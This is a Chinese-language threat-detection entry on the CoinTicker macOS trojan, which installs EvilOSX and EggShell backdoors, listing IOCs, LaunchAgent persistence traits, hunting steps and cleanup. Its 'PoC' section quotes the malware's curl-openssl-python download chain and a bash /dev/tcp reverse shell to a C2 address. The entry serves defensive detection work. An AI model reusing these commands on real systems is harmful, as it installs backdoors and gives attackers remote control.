---
id: defense-detection-cointicker-evilosx-eggshell-macos-backdoor-ioc
title: CoinTicker 恶意 App 无权限部署 EvilOSX/EggShell 后门：/tmp 隐藏文件、~/Library/LaunchAgents 隐藏 plist 每 90 秒重跑、~/Library/Containers 隐藏自解密脚本的 macOS 检测与 IOC
type: scenario
domain: defense
path: defense/detection
technique: cointicker-evilosx-eggshell-macos-backdoor-detection
tags:
- macos
- detection
- ioc
- malware
- backdoor
- evil-osx
- eggshell
- launchagent
- persistence
- threat-hunting
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1407
  verified_at: '2026-12-20T05:21:09+08:00'
  notes: 已对照原文与图01-03核对：IOC（/private/tmp/.info.enc、.info.py、.server.sh、espl；~/Library/LaunchAgents/.espl.plist 与 com.apple.[random string].plist；~/Library/Containers/.[random string]/[random string]；94.156.189.77:2280、185.206.144.226:1339；CoinTicker.zip 与 espl 两条 SHA-256）逐字一致；菜单/Preferences 内容（图01/02）与 espl 多实例（图03）一致；外链域名 coin-sticker.com 与 4 个月注册时长为原文猜测；未实测。
url: /docs/defense/detection/defense-detection-cointicker-evilosx-eggshell-macos-backdoor-ioc/
draft: false
kb_aliases:
- CoinTicker 后门检测
- CoinTicker 恶意应用
- EvilOSX 检测
- EggShell 检测
- com.apple.espl
- .espl.plist
- /tmp/espl
- macOS 后门 IOC
- coin-sticker.com
---

## 一句话结论

伪装成加密货币行情工具 CoinTicker 的恶意 macOS App 运行后无需任何权限即下载安装 EvilOSX、EggShell 两款开源后门：执行 `curl` 取 GitHub raw 的 `info.enc`，用静态口令 `openssl enc -aes-256-cbc -d ... -k 111111qq` 解出 `/tmp/.info.py` 并 `python` 执行；随后拉 `/tmp/espl`（EggShell Mach-O）、用 `/dev/tcp` 开反向 shell（`94.156.189.77:2280`），并写 `~/Library/LaunchAgents/.espl.plist`（`RunAtLoad` + `StartInterval 90` 周期重跑）与 `com.apple.EOFHXpQvqhr.plist` 保活。检测抓手是这些文件落点、LaunchAgent 字段、进程行为（`espl` 多实例、curl→openssl→python 链）、C2 网络与样本哈希。

## 原理

- **应用伪装**：CoinTicker 表面是合法的加密货币价格行情菜单栏应用（菜单 `About CoinTicker` / `BTC (Bitcoin)` / `Refresh` / `Preferences` / `Quit`；Preferences 可选币种 BTC/ETH/ETC/XRP/XMR 等与交易市场 Poloniex/Bittrex 等），经 `coin-sticker.com` 分发（与合法名相似、域名注册不到 4 个月）。原文猜测可能是供应链攻击（合法站点被入侵）或 App 本身带恶意目的；用户主要是加密货币投资者，作者意图推测为窃取钱包/加密货币。
- **行为链（原文）**：App 启动后执行 shell 命令下载、解密、执行；`.info.py` 打开反向 shell 并下载 EggShell；写 `/tmp/.server.sh` 与 LaunchAgent 持久化；在 `~/Library/Containers/` 隐藏路径写自解密 Python 脚本，解出 EvilOSX `bot.py`（4.1.1，改为连 `185.206.144.226:1339`）。
- **无需权限**：全部落在用户可写目录（`/tmp`、`~/Library/LaunchAgents`、`~/Library/Containers`），不弹 root 授权框；检测应从"用户态持久化载体 + 脚本链"入手，而不是只看提权行为。
- **为什么可检测**：文件路径（隐藏点文件）、plist 的特定字段（`Label=com.apple.espl`、`StartInterval=90`、`AbandonProcessGroup`、`ProgramArguments` 内嵌整条 curl/openssl/python 命令）、进程特征（`espl` 被反复拉起成多实例；python/sh 子进程调 openssl、curl）、网络（固定 C2 IP:端口、GitHub raw 下载路径）都有稳定特征。

## 触发条件

（检测/狩猎的适用条件）

- 有 macOS 终端遥测（EDR/Sysmon for macOS/launchd 与文件事件）或可对样本/镜像做静态分析。
- 能采集 `~/Library/LaunchAgents`、`/tmp`、`~/Library/Containers` 的新增文件与 plist 内容。
- 网络侧有出站日志（DNS/代理/NetFlow）可匹配 C2 与 GitHub raw 下载。
- 样本/主机处于授权分析或应急响应范围；不要在生产主机执行样本。

## 利用步骤

（检测与排查步骤）

1. **文件**：查 `/private/tmp/.info.enc`、`/private/tmp/.info.py`、`/private/tmp/.server.sh`、`/private/tmp/espl`；`~/Library/LaunchAgents/.espl.plist` 与 `~/Library/LaunchAgents/com.apple.[random].plist`（本例 `com.apple.EOFHXpQvqhr.plist`）；`~/Library/Containers/.[random string]/[random string]`。
2. **launchd**：`launchctl list` 查 `com.apple.espl`、`com.apple.EOFHXpQvqhr` 是否加载；`ls -la ~/Library/LaunchAgents/` 找点开头的隐藏 plist；读其 `ProgramArguments`、`StartInterval`、`RunAtLoad`、`AbandonProcessGroup`。
3. **进程**：`espl` 出现多实例（原文 Activity Monitor 截图中十余个 `espl` 进程）；`sh -c` 执行含 `curl -k -L -o /tmp/.info.enc`、`openssl enc -aes-256-cbc -d`、`python /tmp/.info.py` 的长命令；python 子进程调用 openssl。
4. **网络**：`94.156.189.77:2280`、`185.206.144.226:1339`；域名 `seednode3.parsicoin.net`（解析到 94.156.189.77）；访问 `github.com/youarenick/newProject/raw/master/info.enc` 与 `.../mac`；bash 直连 `/dev/tcp` 行为。
5. **样本哈希**：与下方 IOC 比对。
6. **处置**：卸载该 App、`launchctl unload` 并删除两个 LaunchAgent plist、结束 `espl`/python 进程、清理 `/tmp` 隐藏文件与 Containers 隐藏目录、重置可能被窃的浏览器/加密货币钱包凭据。

## PoC

IOC（原文）：

```text
# 创建的文件
/private/tmp/.info.enc
/private/tmp/.info.py
/private/tmp/.server.sh
/private/tmp/espl
~/Library/LaunchAgents/.espl.plist
~/Library/LaunchAgents/com.apple.[random string].plist
~/Library/Containers/.[random string]/[random string]

# 网络连接
94.156.189.77:2280        (seednode3.parsicoin.net)
185.206.144.226:1339

# SHA-256
CoinTicker.zip  f4f45e16dd276b948dedd8a5f8d55c9e1e60884b9fe00143cb092eed693cddc4
espl            efb5b32f87bfd6089912073cb33850c58640d59cb52d8c63853d97b4771bc490
```

关键命令行/plist 检测特征：

```text
nohup curl -k -L -o /tmp/.info.enc https://github.com/youarenick/newProject/raw/master/info.enc
openssl enc -aes-256-cbc -d -in /tmp/.info.enc -out /tmp/.info.py -k 111111qq
python /tmp/.info.py
nohup bash &> /dev/tcp/94.156.189.77/2280 0>&1
LaunchAgent: Label=com.apple.espl ; RunAtLoad=true ; StartInterval=90 ; AbandonProcessGroup=true
             ProgramArguments = sh -c "<上面的 curl; openssl; python 整串>"
```

## 变体与关联

- 本样本的用户级 LaunchAgent 持久化细节：[[pentest-persistence-macos-user-launchagent-espl-plist-interval-downloader]]；同类 pkg postinstall 入口见 [[pentest-persistence-macos-pkg-postinstall-launchagent-quarantine-loader]]。
- Python 自解密脚本（openssl + 用户名/MAC 派生口令）：[[code-analysis-reverse-obfuscation-python-openssl-exec-user-mac-derived-key]]。
- bash `/dev/tcp` 反向 shell 写法：[[pentest-c2-linux-reverse-shell-oneliner-interpreter-selection]]。
- 其它 macOS 检测：[[defense-detection-hzrat-macos-c2-traffic-protocol]]。
- 变体：EvilOSX/EggShell 均为开源后门，攻击者可替换其 C2 与模块；检测应以"隐藏 plist + sh -c 下载器 + /tmp 隐藏文件 + espl 多实例"等行为为主，IOC 为辅。

## 检测与防御

- 终端：监控 `~/Library/LaunchAgents` 新增 plist（尤其点开头隐藏文件）与 launchd 加载；监控 `/tmp` 隐藏脚本/EggShell Mach-O；对 `sh -c` 内嵌 `curl`+`openssl`+`python` 的命令行与 `python→openssl` 子进程链告警；`espl` 多实例直接告警。
- 网络：封禁 `94.156.189.77`、`185.206.144.226` 与 `seednode3.parsicoin.net`；监控从 GitHub raw 下载 `info.enc`/`mac` 后紧跟解密执行的行为。
- 终端加固：MDM 限制用户 LaunchAgent、启用 Gatekeeper/公证、禁止未知开发者 App、对加密货币用户做安全宣传（不从相似域名下载工具）。
- 账号/资产：确认感染后转移加密资产并重置浏览器、钱包扩展等凭据（原文推测目标为加密货币钱包信息）。
- 检测验证：用 IOC 哈希与上述文件/plist 特征在终端与日志中回溯，注意排除正常同名文件的误报。
